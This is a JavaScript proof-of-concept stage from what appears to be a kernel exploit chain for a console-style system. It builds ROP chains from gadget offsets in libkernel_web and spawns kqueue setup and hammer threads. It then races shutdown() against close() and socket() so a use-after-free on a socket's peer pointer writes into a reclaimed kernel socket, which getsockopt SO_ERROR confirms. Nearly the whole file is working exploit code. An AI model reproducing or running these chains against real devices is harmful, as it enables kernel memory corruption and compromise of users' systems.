// probe110 — Stage B: wide-window so_peer UAF with an observable SO_ERROR hit.
//
// Setup thread: create N kqueues and attach EVFILT_READ to the driver S.
//   * sets SB_KNOTE on S (+0x178 bit 0x100), so 0x80b2d7c0(S) takes the long
//     branch and calls 0x80b2d650(S, S+0x88) before using the peer.
//   * the changelist ident must be S's run-time fd; the chain fills it with
//     `pop rdi,&sv; mov edi,[rdi]; pop rsi,&ch; mov [rsi],edi`
//     (libkernel_web RVA 0x2bc07 = mov [rsi],edi; ret).
// Hammer thread: loop shutdown(S, SHUT_RDWR). Each call captures
//   rbx=[S+0x448]=L, runs the knote loop, then *(u16*)(L+0x76)=0xa5.
// Main: let setup finish, start the hammer, then close(L) during a call and
//   immediately socket() (same-thread LIFO reclaim of L's 0x568 socket zone).
//   The in-flight shutdown writes 0xa5 into the reclaimed socket; after a
//   short wait, getsockopt(newfd, SO_ERROR) returns 0xa5.
//
// Miss = val 0 (no panic); the link self-clears when L closes.
const P110_IFINDEX = -1;
const P110_KQ = 32;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const backing = native_context.stage.backing;
  const SOCKPAIR = b + 0x1cb00;
  const NLC = b + 0x1d570;
  const KQUEUE = b + 0x1d2d0;
  const KEVENT = b + 0x1b4b0;
  const THR = b + 0x1d470;
  const THR_EXIT = b + 0x1b6d0;
  const MOV_EDI = native_context.module + 0x25b5a51; // mov edi,[rdi]; ret
  const STORE_EDI = b + 0x2bc07; // mov [rsi],edi; ret
  const WRAP = t.syscall_wrapper;

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };

  const sv = m(16);
  write32(sv + 8, 0xffffffff);
  const ch = m(0x20);
  write16(ch + 8, -1); // EVFILT_READ
  write16(ch + 10, 1); // EV_ADD
  const scratch = m(8);
  const kret = m(8);
  const val = m(4);
  const lenp = m(4);
  write32(lenp, 4);
  const ts = m(16);
  write64(ts, 0);
  write64(ts + 8, 1000000);

  const mkThread = (st, size, H) => {
    const tls = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const p = m(0x68);
    write64(p, t.pop_rax); // consume thr_new sentinel
    write64(p + 0x10, st);
    write64(p + 0x18, size);
    write64(p + 0x20, tls);
    write64(p + 0x30, ct);
    write64(p + 0x38, pt);
    return p;
  };
  const emitLoop = (H, words) => {
    for (let i = 0; i < words.length; i++) write64(H + i * 8, words[i]);
  };

  // ---- setup thread: N kqueues, EVFILT_READ on S ----
  const st0 = m(0x4000);
  const H0 = st0 + 0x2000;
  const w0 = [];
  for (let i = 0; i < P110_KQ; i++) {
    w0.push(
      KQUEUE,
      t.pop_rdi, scratch, t.store_rax,
      t.pop_rdi, sv, MOV_EDI,
      t.pop_rsi, ch, STORE_EDI,
      t.pop_rdi, scratch, MOV_EDI,
      t.pop_rdx, 1,
      t.pop_rcx, 0,
      t.pop_r8, 0,
      t.pop_r9, 0,
      KEVENT,
      t.pop_rdi, kret, t.store_rax,
    );
  }
  w0.push(t.pop_rdi, 0, THR_EXIT);
  emitLoop(H0, w0);
  const param0 = mkThread(st0, 0x2000, H0);

  // ---- hammer thread: loop shutdown(S, SHUT_RDWR) ----
  const st1 = m(0x800);
  const H1 = st1 + 0x400;
  const w1 = [
    t.pop_rax, 134,
    t.pop_rdi, sv, MOV_EDI,
    t.pop_rsi, 2,
    t.pop_rdx, 0,
    t.pop_rcx, 0,
    t.pop_r8, 0,
    t.pop_r9, 0,
    WRAP,
    t.pop_rsp, H1,
  ];
  emitLoop(H1, w1);
  const param1 = mkThread(st1, 0x400, H1);

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;
  const sleep = (tag) => calls.push({ rax: 240, address: WRAP, args: [ts, 0, 0, 0, 0, 0], tag });

  calls.push({ address: SOCKPAIR, args: [1, 1, 0, sv], tag: 'sp' });
  calls.push({ address: NLC, args: [P110_IFINDEX, 0x20000024, sv, 12], tag: 'link24' });
  calls.push({ address: THR, args: [param0, 0x68], tag: 'thr_setup' });
  sleep('settle');
  calls.push({ address: THR, args: [param1, 0x68], tag: 'thr_hammer' });
  sleep('warm');

  // close(L) — fd from sv+4
  {
    const self = nextSlot();
    calls.push({
      raw: [
        t.pop_rax, 6,
        t.pop_rdi, sv + 4, MOV_EDI,
        t.pop_rsi, 0, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
        WRAP,
        t.pop_rdi, self, t.store_rax,
      ],
      tag: 'closeL',
    });
  }

  // new socket: same-thread LIFO reclaim of L's slot
  const cs = nextSlot();
  calls.push({ address: b + 0x1bb10, args: [2, 1, 0], tag: 'sockC' });
  sleep('let_write');

  // getsockopt(C, SOL_SOCKET, SO_ERROR)
  {
    const self = nextSlot();
    calls.push({
      raw: [
        t.pop_rax, 118,
        t.pop_rdi, cs, MOV_EDI,
        t.pop_rsi, 0xffff,
        t.pop_rdx, 0x1007,
        t.pop_rcx, val,
        t.pop_r8, lenp,
        t.pop_r9, 0,
        WRAP,
        t.pop_rdi, self, t.store_rax,
      ],
      tag: 'getSO',
    });
  }
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [
    { tag: 'sv', addr: sv, length: 16 },
    { tag: 'val', addr: val, length: 4 },
    { tag: 'kret', addr: kret, length: 8 },
  ];
  return calls;
}
